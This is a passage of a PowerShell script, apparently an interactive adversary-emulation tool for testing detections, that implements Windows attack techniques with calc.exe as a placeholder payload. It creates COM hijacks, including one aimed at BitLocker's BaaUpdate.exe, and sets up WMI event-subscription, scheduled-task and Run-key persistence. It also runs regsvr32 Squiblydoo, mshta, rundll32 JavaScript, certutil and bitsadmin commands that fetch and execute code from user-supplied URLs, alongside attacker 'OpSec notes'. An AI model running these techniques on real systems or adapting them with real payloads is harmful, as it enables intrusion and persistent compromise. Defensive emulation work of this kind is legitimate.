                    New-Item -Path $inprocPath -Force | Out-Null
                    Set-ItemProperty -Path $inprocPath -Name "(Default)" -Value "C:\Windows\System32\calc.exe"
                    Set-ItemProperty -Path $inprocPath -Name "ThreadingModel" -Value "Apartment"
                    
                    Write-Host ""
                    Write-Host "  [+] Test COM hijack created!" -ForegroundColor Green
                    Write-Host "  [*] Hijacked CLSID: $hijackCLSID" -ForegroundColor Cyan
                    Write-Host "  [*] When BaaUpdate.exe runs, it will try to load this CLSID" -ForegroundColor Gray
                    Write-Host ""
                    Write-Host "  [!] To remove:" -ForegroundColor Yellow
                    Write-Host "      Remove-Item -Path '$clsidPath' -Recurse -Force" -ForegroundColor Gray
                    
                    Log-TestResult -TestName "BitlockMove COM Hijack" -Status "SUCCESS" -Details "Created test hijack for CLSID $hijackCLSID" -Technique "BitLocker DCOM Hijacking"
                } else {
                    Write-Host "  [-] Cancelled" -ForegroundColor Gray
                }
            } else {
                Write-Host "  [-] BaaUpdate.exe not found (BitLocker may not be installed)" -ForegroundColor Red
                Write-Host "  [*] This technique primarily works on Client systems with BitLocker" -ForegroundColor Gray
            }
            
            Write-Host ""
            Write-Host "  [*] OpSec Notes:" -ForegroundColor Cyan
            Write-Host "      - Mainly works on Client systems (not servers)" -ForegroundColor Gray
            Write-Host "      - Executes in logged-in user context" -ForegroundColor Gray
            Write-Host "      - No need to impersonate or steal credentials" -ForegroundColor Gray
            Write-Host "      - Detection: Monitor BaaUpdate.exe loading unusual DLLs" -ForegroundColor Gray
            
            Log-TestResult -TestName "BitlockMove Access Test" -Status "SUCCESS" -Details "BDEUILauncher accessible" -Technique "BitLocker DCOM"
        } else {
            Write-Host "  [-] BDEUILauncher CLSID not accessible" -ForegroundColor Red
            Write-Host "  [*] BitLocker components may not be available" -ForegroundColor Gray
            Log-TestResult -TestName "BitlockMove Access Test" -Status "FAILED" -Details "CLSID not accessible" -Technique "BitLocker DCOM"
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Write-Host "  [*] BitLocker components may not be installed/enabled" -ForegroundColor Gray
        Log-TestResult -TestName "BitlockMove" -Status "ERROR" -Details $_.Exception.Message -Technique "BitLocker DCOM Hijacking"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-COMWinMgmt {
    Write-Host ""
    Write-Host "  [*] Testing WinMgmt (Alternative WMI COM access)..." -ForegroundColor Yellow
    Write-Host "  [*] This is another way to access WMI via COM" -ForegroundColor Cyan
    Write-Host ""
    
    try {
        $wmi = New-Object -ComObject WbemScripting.SWbemLocator
        $service = $wmi.ConnectServer(".", "root\cimv2")
        
        Write-Host "  [+] SUCCESS! Connected to WMI via WinMgmt" -ForegroundColor Green
        Write-Host ""
        Write-Host "  [*] Launching calc.exe via this WMI connection..." -ForegroundColor Yellow
        
        $process = $service.Get("Win32_Process")
        $result = $process.Create("calc.exe")
        
        if ($result -eq 0) {
            Write-Host "  [+] Calc.exe launched successfully!" -ForegroundColor Green
            Write-Host "  [*] This demonstrates alternative WMI COM access" -ForegroundColor Cyan
            Log-TestResult -TestName "COM WinMgmt" -Status "SUCCESS" -Details "Executed calc.exe via WinMgmt" -Technique "WinMgmt"
        } else {
            Write-Host "  [-] Execution failed with code: $result" -ForegroundColor Red
            Log-TestResult -TestName "COM WinMgmt" -Status "FAILED" -Details "Return code: $result" -Technique "WinMgmt"
        }
        
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($service) | Out-Null
        [System.Runtime.Interopservices.Marshal]::ReleaseComObject($wmi) | Out-Null
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM WinMgmt" -Status "ERROR" -Details $_.Exception.Message -Technique "WinMgmt"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Show-ExecutableCOMObjects {
    Write-Host ""
    Write-Host "  [*] Scanning for executable COM objects..." -ForegroundColor Yellow
    Write-Host ""
    
    $comObjects = @(
        "WScript.Shell",
        "Shell.Application",
        "WScript.Network",
        "MMC20.Application",
        "Excel.Application",
        "Word.Application",
        "Outlook.Application",
        "Schedule.Service",
        "Scriptlet.TypeLib",
        "ShellBrowserWindow",
        "htmlfile",
        "WbemScripting.SWbemLocator",
        "InternetExplorer.Application",
        "WinHttp.WinHttpRequest.5.1",
        "MSXML2.XMLHTTP",
        "MSXML2.ServerXMLHTTP",
        "Microsoft.Update.Session",
        "Microsoft.Update.AutoUpdate"
    )
    
    $available = 0
    $unavailable = 0
    
    foreach ($obj in $comObjects) {
        try {
            $test = New-Object -ComObject $obj -ErrorAction Stop
            Write-Host "  [+] " -NoNewline -ForegroundColor Green
            Write-Host $obj -NoNewline -ForegroundColor White
            Write-Host " - Available" -ForegroundColor Green
            [System.Runtime.Interopservices.Marshal]::ReleaseComObject($test) | Out-Null
            $available++
        } catch {
            Write-Host "  [-] " -NoNewline -ForegroundColor Red
            Write-Host $obj -NoNewline -ForegroundColor White
            Write-Host " - Not Available" -ForegroundColor Red
            $unavailable++
        }
    }
    
    Write-Host ""
    Write-Host "  [*] Summary: $available available, $unavailable not available" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

# ============================================================================
# PERSISTENCE TECHNIQUES
# ============================================================================

function Invoke-WMIEventSubscription {
    Write-Host ""
    Write-Host "  [!] WARNING: This will create a PERMANENT WMI event subscription!" -ForegroundColor Red
    Write-Host "  [*] Event: Process named 'neb_test_trigger.exe' starts" -ForegroundColor Yellow
    Write-Host "  [*] Action: Launch calc.exe" -ForegroundColor Yellow
    Write-Host ""
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled." -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Creating WMI event subscription..." -ForegroundColor Yellow
    
    try {
        $filterName = "NEBULA_Test_Filter"
        $consumerName = "NEBULA_Test_Consumer"
        
        # Remove existing if present
        Get-WmiObject -Namespace root\subscription -Class __EventFilter | Where-Object {$_.Name -eq $filterName} | Remove-WmiObject
        Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer | Where-Object {$_.Name -eq $consumerName} | Remove-WmiObject
        Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding | Where-Object {$_.Filter.Name -eq $filterName} | Remove-WmiObject
        
        # Create filter
        $query = "SELECT * FROM __InstanceCreationEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name = 'neb_test_trigger.exe'"
        $filter = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{
            Name = $filterName
            EventNamespace = "root\cimv2"
            QueryLanguage = "WQL"
            Query = $query
        }
        
        # Create consumer
        $consumer = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{
            Name = $consumerName
            CommandLineTemplate = "calc.exe"
        }
        
        # Bind them
        Set-WmiInstance -Namespace root\subscription -Class __FilterToConsumerBinding -Arguments @{
            Filter = $filter
            Consumer = $consumer
        }
        
        Write-Host "  [+] SUCCESS! WMI Event Subscription created" -ForegroundColor Green
        Write-Host "  [*] Filter Name: $filterName" -ForegroundColor Cyan
        Write-Host "  [*] Trigger: Process 'neb_test_trigger.exe' starts" -ForegroundColor Cyan
        Write-Host "  [*] Action: Launches calc.exe" -ForegroundColor Cyan
        Write-Host ""
        Write-Host "  [!] To remove:" -ForegroundColor Yellow
        Write-Host "      Get-WmiObject -Namespace root\subscription -Class __EventFilter | Where Name -eq '$filterName' | Remove-WmiObject" -ForegroundColor Gray
        Write-Host "      Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer | Where Name -eq '$consumerName' | Remove-WmiObject" -ForegroundColor Gray
        Write-Host "      Get-WmiObject -Namespace root\subscription -Class __FilterToConsumerBinding | Where Filter.Name -eq '$filterName' | Remove-WmiObject" -ForegroundColor Gray
        
        Log-TestResult -TestName "WMI Event Subscription" -Status "SUCCESS" -Details "Created $filterName" -Technique "WMI Persistence"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "WMI Event Subscription" -Status "ERROR" -Details $_.Exception.Message -Technique "WMI Persistence"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-ScheduledTaskCOM {
    Write-Host ""
    Write-Host "  [*] Scheduled Task via COM (Alternative Method)" -ForegroundColor Yellow
    Write-Host "  [!] Note: This uses schtasks.exe directly" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled." -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Creating scheduled task..." -ForegroundColor Yellow
    
    try {
        $taskName = "NEBULA_Alt_Task"
        
        # Remove if exists
        schtasks /delete /tn $taskName /f 2>&1 | Out-Null
        
        # Create task using schtasks
        $time = (Get-Date).AddMinutes(60).ToString("HH:mm")
        $command = "schtasks /create /tn $taskName /tr calc.exe /sc once /st $time /f"
        
        $result = schtasks /create /tn $taskName /tr "calc.exe" /sc once /st $time /f 2>&1
        
        if ($LASTEXITCODE -eq 0) {
            Write-Host "  [+] SUCCESS! Scheduled task created" -ForegroundColor Green
            Write-Host "  [*] Task Name: $taskName" -ForegroundColor Cyan
            Write-Host "  [*] Action: Launch calc.exe" -ForegroundColor Gray
            Write-Host "  [*] Scheduled for: $time" -ForegroundColor Gray
            Write-Host ""
            Write-Host "  [!] To remove: schtasks /delete /tn $taskName /f" -ForegroundColor Yellow
            Log-TestResult -TestName "Scheduled Task (schtasks)" -Status "SUCCESS" -Details "Task: $taskName" -Technique "LOLBAS - Schtasks"
        } else {
            Write-Host "  [-] FAILED to create task" -ForegroundColor Red
            Log-TestResult -TestName "Scheduled Task (schtasks)" -Status "FAILED" -Details "Exit code: $LASTEXITCODE" -Technique "LOLBAS - Schtasks"
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "Scheduled Task (schtasks)" -Status "ERROR" -Details $_.Exception.Message -Technique "LOLBAS - Schtasks"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-RegistryRunKey {
    Write-Host ""
    Write-Host "  [!] This will create a Registry Run key for persistence" -ForegroundColor Yellow
    Write-Host "  [*] Key: HKCU\Software\Microsoft\Windows\CurrentVersion\Run" -ForegroundColor Cyan
    Write-Host "  [*] Name: NEBULA_Test" -ForegroundColor Cyan
    Write-Host "  [*] Value: calc.exe" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled." -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Creating registry run key..." -ForegroundColor Yellow
    
    try {
        $runKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
        $valueName = "NEBULA_Test"
        
        # Remove if exists
        if (Get-ItemProperty -Path $runKey -Name $valueName -ErrorAction SilentlyContinue) {
            Remove-ItemProperty -Path $runKey -Name $valueName -Force
        }
        
        # Create the run key
        Set-ItemProperty -Path $runKey -Name $valueName -Value "calc.exe" -Type String
        
        Write-Host "  [+] SUCCESS! Registry Run key created" -ForegroundColor Green
        Write-Host "  [*] Path: $runKey\$valueName" -ForegroundColor Cyan
        Write-Host "  [*] Will execute calc.exe on user logon" -ForegroundColor Gray
        Write-Host ""
        Write-Host "  [!] To remove:" -ForegroundColor Yellow
        Write-Host "      Remove-ItemProperty -Path '$runKey' -Name '$valueName'" -ForegroundColor Gray
        
        Log-TestResult -TestName "Registry Run Key" -Status "SUCCESS" -Details "Created $valueName" -Technique "Registry Persistence"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "Registry Run Key" -Status "ERROR" -Details $_.Exception.Message -Technique "Registry Persistence"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-StartupFolder {
    Write-Host ""
    Write-Host "  [*] Checking Startup folder locations..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $shell = New-Object -ComObject Shell.Application
        $startupFolder = [Environment]::GetFolderPath("Startup")
        
        Write-Host "  [+] Current user startup: $startupFolder" -ForegroundColor Green
        
        if (Test-Path $startupFolder) {
            $items = Get-ChildItem $startupFolder
            Write-Host "  [*] Items in startup: $($items.Count)" -ForegroundColor Cyan
        }
        
        Log-TestResult -TestName "Startup Folder" -Status "SUCCESS" -Details "Path: $startupFolder" -Technique "Startup Persistence"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "Startup Folder" -Status "ERROR" -Details $_.Exception.Message -Technique "Startup Persistence"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Show-WMIFilterConsumer {
    Write-Host ""
    Write-Host "  [*] Listing existing WMI Event Filters..." -ForegroundColor Yellow
    Write-Host ""
    
    try {
        $filters = Get-WmiObject -Namespace root\subscription -Class __EventFilter
        Write-Host "  [+] Found $($filters.Count) event filters" -ForegroundColor Green
        Write-Host ""
        
        foreach ($filter in $filters | Select-Object -First 5) {
            Write-Host "  ► Name: $($filter.Name)" -ForegroundColor Cyan
            Write-Host "    Query: $($filter.Query)" -ForegroundColor Gray
            Write-Host ""
        }
        
        Log-TestResult -TestName "WMI Filter List" -Status "SUCCESS" -Details "Filters: $($filters.Count)" -Technique "WMI Enumeration"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "WMI Filter List" -Status "ERROR" -Details $_.Exception.Message -Technique "WMI Enumeration"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Test-COMHijacking {
    Write-Host ""
    Write-Host "  [*] COM Hijacking Atomic Test" -ForegroundColor Yellow
    Write-Host "  [*] This will create a test COM hijack registry entry" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled." -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Creating test COM hijack..." -ForegroundColor Yellow
    
    try {
        # Use a safe CLSID that won't break anything
        $testCLSID = "{NEBULA-TEST-0000-0000-000000000001}"
        $clsidPath = "HKCU:\Software\Classes\CLSID\$testCLSID"
        $inprocPath = "$clsidPath\InprocServer32"
        
        # Remove if exists
        if (Test-Path $clsidPath) {
            Remove-Item -Path $clsidPath -Recurse -Force
        }
        
        # Create CLSID key
        New-Item -Path $clsidPath -Force | Out-Null
        Set-ItemProperty -Path $clsidPath -Name "(Default)" -Value "NEBULA Test COM Object"
        
        # Create InprocServer32 key
        New-Item -Path $inprocPath -Force | Out-Null
        Set-ItemProperty -Path $inprocPath -Name "(Default)" -Value "C:\Windows\System32\calc.exe"
        Set-ItemProperty -Path $inprocPath -Name "ThreadingModel" -Value "Apartment"
        
        Write-Host "  [+] SUCCESS! Test COM hijack created" -ForegroundColor Green
        Write-Host "  [*] CLSID: $testCLSID" -ForegroundColor Cyan
        Write-Host "  [*] Path: $clsidPath" -ForegroundColor Cyan
        Write-Host "  [*] InprocServer32: C:\Windows\System32\calc.exe" -ForegroundColor Gray
        Write-Host ""
        Write-Host "  [*] This demonstrates the technique without breaking system COM objects" -ForegroundColor Gray
        Write-Host ""
        Write-Host "  [!] To remove:" -ForegroundColor Yellow
        Write-Host "      Remove-Item -Path '$clsidPath' -Recurse -Force" -ForegroundColor Gray
        
        Log-TestResult -TestName "COM Hijacking" -Status "SUCCESS" -Details "Created test CLSID: $testCLSID" -Technique "COM Persistence"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "COM Hijacking" -Status "ERROR" -Details $_.Exception.Message -Technique "COM Persistence"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

# ============================================================================
# LOLBAS TECHNIQUES
# ============================================================================

function Invoke-RegSvr32Squiblydoo {
    Write-Host ""
    Write-Host "  [!] RegSvr32 Squiblydoo Technique" -ForegroundColor Yellow
    Write-Host "  [*] This will execute RegSvr32 with scrobj.dll" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Enter SCT URL (or 'local' for local test file): " -NoNewline -ForegroundColor Yellow
    $url = Read-Host
    
    if ([string]::IsNullOrWhiteSpace($url)) {
        Write-Host "  [-] No URL provided." -ForegroundColor Red
        Start-Sleep -Seconds 1
        return
    }
    
    if ($url -eq "local") {
        $sctPath = Join-Path $PSScriptRoot "examples\regsvr32_squiblydoo.sct"
        if (Test-Path $sctPath) {
            $url = $sctPath
            Write-Host "  [*] Using local SCT file (Atomic Red Team payload)" -ForegroundColor Cyan
        } else {
            Write-Host "  [-] Local SCT file not found at: $sctPath" -ForegroundColor Red
            Start-Sleep -Seconds 1
            return
        }
    }
    
    $command = "regsvr32 /s /n /u /i:$url scrobj.dll"
    
    Write-Host ""
    Write-Host "  [!] This will execute the SCT file" -ForegroundColor Red
    Write-Host "  [*] Command: $command" -ForegroundColor Cyan
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled." -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Executing RegSvr32..." -ForegroundColor Yellow
    
    try {
        Start-Process "regsvr32" -ArgumentList "/s", "/n", "/u", "/i:$url", "scrobj.dll" -NoNewWindow
        Write-Host "  [+] SUCCESS! RegSvr32 executed" -ForegroundColor Green
        Write-Host "  [*] Command: $command" -ForegroundColor Gray
        Log-TestResult -TestName "RegSvr32 Squiblydoo" -Status "SUCCESS" -Details "URL: $url" -Technique "LOLBAS - RegSvr32"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "RegSvr32 Squiblydoo" -Status "ERROR" -Details $_.Exception.Message -Technique "LOLBAS - RegSvr32"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-MSHTA {
    Write-Host ""
    Write-Host "  [!] MSHTA Execution Technique" -ForegroundColor Yellow
    Write-Host ""
    Write-Host "  Options:" -ForegroundColor Cyan
    Write-Host "    1. Local HTA file (Atomic Red Team payload)" -ForegroundColor Gray
    Write-Host "    2. Inline VBScript (calc.exe launcher)" -ForegroundColor Gray
    Write-Host "    3. Custom URL" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-3): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    $command = ""
    switch ($option) {
        "1" {
            $htaPath = Join-Path $PSScriptRoot "examples\mshta_calc.hta"
            if (Test-Path $htaPath) {
                $command = "mshta.exe `"$htaPath`""
                Write-Host "  [*] Using Atomic Red Team HTA payload" -ForegroundColor Cyan
            } else {
                Write-Host "  [-] Local HTA file not found at: $htaPath" -ForegroundColor Red
                Start-Sleep -Seconds 1
                return
            }
        }
        "2" {
            $command = "mshta.exe vbscript:Execute(`"CreateObject(`"`"WScript.Shell`"`").Run `"`"calc.exe`"`",0:close`")"
        }
        "3" {
            Write-Host "  Enter HTA URL: " -NoNewline -ForegroundColor Yellow
            $url = Read-Host
            if ([string]::IsNullOrWhiteSpace($url)) {
                Write-Host "  [-] No URL provided" -ForegroundColor Red
                Start-Sleep -Seconds 1
                return
            }
            $command = "mshta.exe $url"
        }
        default {
            Write-Host "  [-] Invalid option" -ForegroundColor Red
            Start-Sleep -Seconds 1
            return
        }
    }
    
    Write-Host ""
    Write-Host "  [*] Command: $command" -ForegroundColor Cyan
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled." -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Executing MSHTA..." -ForegroundColor Yellow
    
    try {
        Start-Process "cmd.exe" -ArgumentList "/c", $command -NoNewWindow
        Write-Host "  [+] SUCCESS! MSHTA executed" -ForegroundColor Green
        Log-TestResult -TestName "MSHTA Execution" -Status "SUCCESS" -Details "Command: $command" -Technique "LOLBAS - MSHTA"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "MSHTA Execution" -Status "ERROR" -Details $_.Exception.Message -Technique "LOLBAS - MSHTA"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-Rundll32JS {
    Write-Host ""
    Write-Host "  [!] Rundll32 JavaScript Protocol Execution" -ForegroundColor Yellow
    Write-Host ""
    Write-Host "  Options:" -ForegroundColor Cyan
    Write-Host "    1. Inline JavaScript (calc.exe launcher)" -ForegroundColor Gray
    Write-Host "    2. Local SCT file (Atomic Red Team payload)" -ForegroundColor Gray
    Write-Host ""
    Write-Host "  Select option (1-2): " -NoNewline -ForegroundColor Yellow
    $option = Read-Host
    
    $command = ""
    switch ($option) {
        "1" {
            $command = 'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";new ActiveXObject("WScript.Shell").Run("calc.exe");'
        }
        "2" {
            $sctPath = Join-Path $PSScriptRoot "examples\rundll32_calc.sct"
            if (Test-Path $sctPath) {
                $command = "rundll32.exe javascript:`"\..\mshtml,RunHTMLApplication `";document.write();GetObject(`"script:$sctPath`")"
                Write-Host "  [*] Using Atomic Red Team SCT payload" -ForegroundColor Cyan
            } else {
                Write-Host "  [-] Local SCT file not found at: $sctPath" -ForegroundColor Red
                Start-Sleep -Seconds 1
                return
            }
        }
        default {
            Write-Host "  [-] Invalid option" -ForegroundColor Red
            Start-Sleep -Seconds 1
            return
        }
    }
    
    Write-Host ""
    Write-Host "  [*] Command: $command" -ForegroundColor Cyan
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled." -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Executing via Rundll32..." -ForegroundColor Yellow
    
    try {
        Start-Process "cmd.exe" -ArgumentList "/c", $command -NoNewWindow
        Write-Host "  [+] SUCCESS! Rundll32 JavaScript executed" -ForegroundColor Green
        Write-Host "  [*] Technique: JavaScript protocol handler" -ForegroundColor Gray
        Log-TestResult -TestName "Rundll32 JavaScript" -Status "SUCCESS" -Details "Command: $command" -Technique "LOLBAS - Rundll32"
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "Rundll32 JavaScript" -Status "ERROR" -Details $_.Exception.Message -Technique "LOLBAS - Rundll32"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-CertUtil {
    Write-Host ""
    Write-Host "  [!] CertUtil Download Technique (Atomic Red Team)" -ForegroundColor Yellow
    Write-Host "  [*] This will download a file using certutil" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Enter URL (or 'test' for safe test, or 'ref' for reference): " -NoNewline -ForegroundColor Yellow
    $url = Read-Host
    
    if ([string]::IsNullOrWhiteSpace($url)) {
        Write-Host "  [-] No URL provided" -ForegroundColor Red
        Start-Sleep -Seconds 1
        return
    }
    
    if ($url -eq "ref") {
        $refPath = Join-Path $PSScriptRoot "examples\certutil_download.txt"
        if (Test-Path $refPath) {
            Write-Host ""
            Write-Host "  [*] Atomic Red Team CertUtil Reference:" -ForegroundColor Yellow
            Write-Host ""
            Get-Content $refPath | ForEach-Object { Write-Host "  $_" -ForegroundColor Gray }
            Write-Host ""
            Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
            $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
            return
        } else {
            Write-Host "  [-] Reference file not found" -ForegroundColor Red
            Start-Sleep -Seconds 1
            return
        }
    }
    
    $outputFile = "$env:TEMP\nebula_certutil_test.txt"
    
    if ($url -eq "test") {
        $url = "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/LICENSE.txt"
        Write-Host "  [*] Safe test: Downloading Atomic Red Team license" -ForegroundColor Cyan
    } else {
        Write-Host ""
        Write-Host "  [!] This will download from: $url" -ForegroundColor Red
        Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
        $confirm = Read-Host
        
        if ($confirm -ne "Y") {
            Write-Host "  [-] Cancelled." -ForegroundColor Gray
            Start-Sleep -Seconds 1
            return
        }
    }
    
    $command = "certutil.exe -urlcache -split -f $url `"$outputFile`""
    
    Write-Host ""
    Write-Host "  [*] Executing CertUtil..." -ForegroundColor Yellow
    Write-Host "  [*] Command: $command" -ForegroundColor Gray
    
    try {
        $result = & certutil.exe -urlcache -split -f $url "$outputFile" 2>&1
        if (Test-Path $outputFile) {
            Write-Host "  [+] SUCCESS! File downloaded" -ForegroundColor Green
            Write-Host "  [*] Location: $outputFile" -ForegroundColor Cyan
            Write-Host "  [*] Size: $((Get-Item $outputFile).Length) bytes" -ForegroundColor Gray
            Log-TestResult -TestName "CertUtil Download" -Status "SUCCESS" -Details "URL: $url, File: $outputFile" -Technique "LOLBAS - CertUtil"
        } else {
            Write-Host "  [-] FAILED: File not downloaded" -ForegroundColor Red
            Log-TestResult -TestName "CertUtil Download" -Status "FAILED" -Details "File not found" -Technique "LOLBAS - CertUtil"
        }
    } catch {
        Write-Host "  [-] ERROR: $($_.Exception.Message)" -ForegroundColor Red
        Log-TestResult -TestName "CertUtil Download" -Status "ERROR" -Details $_.Exception.Message -Technique "LOLBAS - CertUtil"
    }
    
    Write-Host ""
    Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
    $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
}

function Invoke-BITSAdmin {
    Write-Host ""
    Write-Host "  [!] BITSAdmin Background Transfer (Atomic Red Team)" -ForegroundColor Yellow
    Write-Host "  [*] This will create a BITS job and download a file" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Enter URL (or 'test' for safe test, or 'ref' for reference): " -NoNewline -ForegroundColor Yellow
    $url = Read-Host
    
    if ([string]::IsNullOrWhiteSpace($url)) {
        Write-Host "  [-] No URL provided" -ForegroundColor Red
        Start-Sleep -Seconds 1
        return
    }
    
    if ($url -eq "ref") {
        $refPath = Join-Path $PSScriptRoot "examples\bitsadmin_transfer.txt"
        if (Test-Path $refPath) {
            Write-Host ""
            Write-Host "  [*] Atomic Red Team BITSAdmin Reference:" -ForegroundColor Yellow
            Write-Host ""
            Get-Content $refPath | ForEach-Object { Write-Host "  $_" -ForegroundColor Gray }
            Write-Host ""
            Write-Host "  Press any key to continue..." -ForegroundColor DarkGray
            $null = $Host.UI.RawUI.ReadKey("NoEcho,IncludeKeyDown")
            return
        } else {
            Write-Host "  [-] Reference file not found" -ForegroundColor Red
            Start-Sleep -Seconds 1
            return
        }
    }
    
    $jobName = "NEBULA_Test_Job"
    $outputFile = "$env:TEMP\nebula_bits_test.txt"
    
    if ($url -eq "test") {
        $url = "https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/LICENSE.txt"
        Write-Host "  [*] Safe test: Downloading Atomic Red Team license" -ForegroundColor Cyan
    }
    
    Write-Host ""
    Write-Host "  [*] Job Name: $jobName" -ForegroundColor Cyan
    Write-Host "  [*] URL: $url" -ForegroundColor Cyan
    Write-Host "  [*] Destination: $outputFile" -ForegroundColor Cyan
    Write-Host ""
    Write-Host "  Continue? (Y/N): " -NoNewline -ForegroundColor Yellow
    $confirm = Read-Host
    
    if ($confirm -ne "Y") {
        Write-Host "  [-] Cancelled." -ForegroundColor Gray
        Start-Sleep -Seconds 1
        return
    }
    
    Write-Host ""
    Write-Host "  [*] Creating BITS job..." -ForegroundColor Yellow
    
    try {
        # Remove existing job if present
        try { bitsadmin /cancel $jobName 2>&1 | Out-Null } catch {}
        
        # Create job
        $result = bitsadmin /create $jobName
        Write-Host "  [*] Created job: $jobName" -ForegroundColor Gray
        
        # Add file
